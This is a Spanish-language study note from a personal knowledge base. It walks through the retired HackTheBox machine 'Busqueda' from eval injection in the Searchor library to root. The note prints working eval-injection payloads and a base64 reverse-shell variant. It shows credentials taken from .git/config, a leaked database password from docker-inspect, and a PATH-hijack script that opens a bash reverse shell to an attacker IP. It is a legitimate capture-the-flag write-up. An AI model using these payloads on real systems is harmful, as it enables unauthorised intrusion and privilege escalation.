---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Busqueda"
formato: máquina
leido: 
aliases:
  - HTB Busqueda
  - Busqueda
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-busqueda

## De qué va

Máquina **Busqueda** de HackTheBox (Linux, Fácil, retirada). Cadena **web → root**: un **eval injection** en la librería Python *Searchor* da RCE; de ahí, credenciales en un `.git/config`, **reúso de contraseña** hacia `sudo`, y un script con `sudo` que corre un `.sh` por nombre relativo → **PATH hijacking**.

## Cadena en una línea

`nmap` → `searcher.htb` (Flask + **Searchor** sobre Werkzeug) → **eval injection** en el parámetro de búsqueda (`')+__import__('os').system('…') #`) → reverse shell como `svc` → `.git/config` en `/var/www/app` con creds `cody:…` → login en Gitea interno → `sudo -l` tras **reusar** la pass para `svc` → `sudo system-checkup.py docker-inspect` filtra la env del contenedor de Gitea (pass de la BBDD) → el mismo script corre `full-checkup.sh` por **ruta relativa** → **PATH hijacking** en `/dev/shm` → root.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento de red]] · [[MOC - Reconocimiento web]] · [[Fingerprinting - matriz de referencia]]
>
> 1. `nmap` → 22 y 80. El 80 redirige a `searcher.htb` → `/etc/hosts`.
> 2. La cabecera `Server: Werkzeug/2.2.2 Python/3.8.10` delata **Flask detrás de Apache como proxy inverso**. El sitio es un buscador unificado que usa la librería **Searchor**.

^recon

## Foothold — eval injection en Searchor

> **Técnica:** [[MOC - Command injection]] · [[Python eval injection]] · [[Shell - conexión reversa]]
>
> 1. Fuzzeando el parámetro `search` con `special-chars.txt`, los caracteres `"`, `'`, `\` devuelven **respuesta de tamaño 0** → el backend los procesa de forma rara (Searchor arma la URL concatenando dentro de un `eval()`).
> 2. Confirmo cerrando la cadena: `')` crashea, `')+'1' #` no. Luego ejecuto:
>    ```
>    ')+__import__('os').system('id') #
>    ```
>    → `uid=1001(svc)`. **RCE confirmado.**
> 3. Reverse shell codificando el bash en base64 dentro del mismo payload para evitar caracteres problemáticos:
>    ```
>    ')+__import__('os').system('echo -n <b64> | base64 -d | bash') #
>    ```
> 4. **Confirma:** shell como `svc`; `user.txt`.

^foothold

## Lateral — creds en .git y reúso de contraseña

> **Técnica:** [[Repositorio .git expuesto]] · [[Búsqueda de credenciales en Linux - matriz de referencia]] · [[Reutilización de contraseñas]]
>
> 1. En `/etc/apache2/sites-available/000-default.conf` descubro un segundo proxy: **Gitea** en `127.0.0.1:3000`.
> 2. `/var/www/app/.git/config` tiene la URL del remoto **con credenciales embebidas**: `cody:jh1usoih2bkjaspwe92@gitea.searcher.htb`.
> 3. La pass de `cody` sirve para loguear en Gitea, y **reusada** habilita `sudo -l` como `svc`:
>    ```
>    (root) NOPASSWD: /usr/bin/python3 /opt/scripts/system-checkup.py *
>    ```

^lateral

## Pivote — fuga de env del contenedor

> **Técnica:** [[Búsqueda de credenciales en Linux - matriz de referencia]]
>
> 1. El `*` en la regla de sudo deja pasar argumentos. `system-checkup.py docker-inspect '{{json .Config}}' <container>` vuelca la config del contenedor de Gitea, incluida su env:
>    ```
>    "GITEA__database__PASSWD=yuiu1hoiu4i5ho1uh"
>    ```
> 2. Esa pass entra a Gitea como `administrator`, donde vive el repo con el código de los scripts.

^pivote

## Root — PATH hijacking

> **Técnica:** [[PATH hijacking]] · [[Enumeración de privesc Linux - matriz de referencia]]
>
> 1. El código de `system-checkup.py` (visto en Gitea) corre `full_checkup()` con `arg_list = ['./full-checkup.sh']` — **ruta relativa**, así que lo busca en el `$PATH`.
> 2. Planto mi `full-checkup.sh` en un directorio escribible y lo pongo primero en el `PATH`:
>    ```bash
>    cd /dev/shm
>    echo 'bash -c "bash -i >& /dev/tcp/10.10.14.x/443 0>&1"' > full-checkup.sh
>    chmod +x full-checkup.sh
>    export PATH=/dev/shm:$PATH
>    sudo /usr/bin/python3 /opt/scripts/system-checkup.py full-checkup
>    ```
> 3. **Confirma:** el script de sudo ejecuta mi `.sh` como root → shell de root; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[MOC - Command injection]] · [[Búsqueda de credenciales en Linux - matriz de referencia]] · [[Enumeración de privesc Linux - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-busqueda`)
- [ ] Candidato a zettel: **Python eval injection** — entrada concatenada dentro de `eval()`; `')+__import__('os').system(…)#` para romper la cadena y ejecutar. Recurre (ver también `[[@htb-bountyhunter]]`). Enlace naranja arriba.
- [ ] Candidato a zettel: **PATH hijacking** — binario/script privilegiado que invoca otro por nombre relativo; se gana poniendo un homónimo primero en `$PATH`. Recurre (ver `[[@htb-oopsie]]`).
- [ ] Candidato a zettel: **reúso de contraseña** y **repositorio .git expuesto** — ambos recurren en varias máquinas; valen zettel propio.

## Notas

El hilo conductor es **una sola contraseña que viaja**: de Searchor (RCE) sale `svc`, de `.git` sale la de `cody`, que reusada abre Gitea y `sudo`, que filtra la de la BBDD… El box premia **no descartar ninguna credencial** y probarla en todo servicio. El privesc final es el clásico más barato: un script con `sudo` que llama a otro sin ruta absoluta.
